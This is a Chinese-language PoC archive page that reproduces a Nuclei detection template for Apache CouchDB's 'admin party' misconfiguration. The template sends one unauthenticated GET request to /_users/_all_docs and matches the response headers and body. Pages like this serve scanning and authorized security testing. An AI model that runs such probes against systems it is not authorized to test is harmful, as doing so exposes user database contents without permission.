---
title: 'couchdb-adminparty: CouchDB Admin Default - Detect'
cve: ''
severity: 高危
type: ''
vendor: apache
product: couchdb admin party
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/couchdb-adminparty.yaml
biupoc_url: https://poc.biu.life/ti/C0Db3dKVRNd1CFRPi9MpOeLdhhVAz27DpUAOhUcs-H8teE3H81Xbza7TazQvrqaiOXY2itgp9CuLumX4EFXCOkp-ztE
references:
- https://guide.couchdb.org/draft/security.html
- https://docs.couchdb.org/en/stable/intro/security.html
- https://stackoverflow.com/questions/8360737/going-back-to-admin-party
- https://medium.com/@eiri/couchdb-authorization-in-nutshell-5ae697fe9a
- https://serverfault.com/questions/742184/couchdb-user-creation-without-authentication-standard-behavior
- https://docs.bitnami.com/aws/infrastructure/couchdb/administration/change-admin-password/
- https://github.com/projectdiscovery/nuclei/issues/299
- https://www.scribd.com/document/750003702/nykaa
- https://www.turnkeylinux.org/couchdb
- https://docs.couchdb.org/en/stable/cve/2017-12635.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-38295
- https://www.sentinelone.com/vulnerability-database/cve-2022-24706/
---

# couchdb-adminparty: CouchDB Admin Default - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C0Db3dKVRNd1CFRPi9MpOeLdhhVAz27DpUAOhUcs-H8teE3H81Xbza7TazQvrqaiOXY2itgp9CuLumX4EFXCOkp-ztE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：couchdb admin party
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CouchDB is susceptible to requests in the context of an admin user.

## PoC

```yaml
id: couchdb-adminparty

info:
  name: CouchDB Admin Default - Detect
  author: organiccrap
  severity: high
  description: CouchDB is susceptible to requests in the context of an admin user.
  reference:
    - https://docs.couchdb.org/en/stable/intro/security.html#authentication-database
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: couchdb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/_users/_all_docs'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - CouchDB/
          - Erlang OTP/
        part: header
        condition: and

      - type: word
        words:
          - total_rows
          - offset
        part: body
        condition: and
# digest: 490a00463044022003c46cd765de10afe97f9c835168d77ae6f03fef1b470a0b7f05aac560841c2302205ffb8552de5c6e5d469bd08ab267be7519f165488e7278d0d9b462ae5c74ef9f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_couchdb-adminparty-couchdb-admin-default-detect.yaml`](../../pocs/2025/2025_couchdb-adminparty-couchdb-admin-default-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/couchdb-adminparty.yaml
- https://guide.couchdb.org/draft/security.html
- https://docs.couchdb.org/en/stable/intro/security.html
- https://stackoverflow.com/questions/8360737/going-back-to-admin-party
- https://medium.com/@eiri/couchdb-authorization-in-nutshell-5ae697fe9a
- https://serverfault.com/questions/742184/couchdb-user-creation-without-authentication-standard-behavior
- https://docs.bitnami.com/aws/infrastructure/couchdb/administration/change-admin-password/
- https://github.com/projectdiscovery/nuclei/issues/299
- https://www.scribd.com/document/750003702/nykaa
- https://www.turnkeylinux.org/couchdb
- https://docs.couchdb.org/en/stable/cve/2017-12635.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-38295
- https://www.sentinelone.com/vulnerability-database/cve-2022-24706/
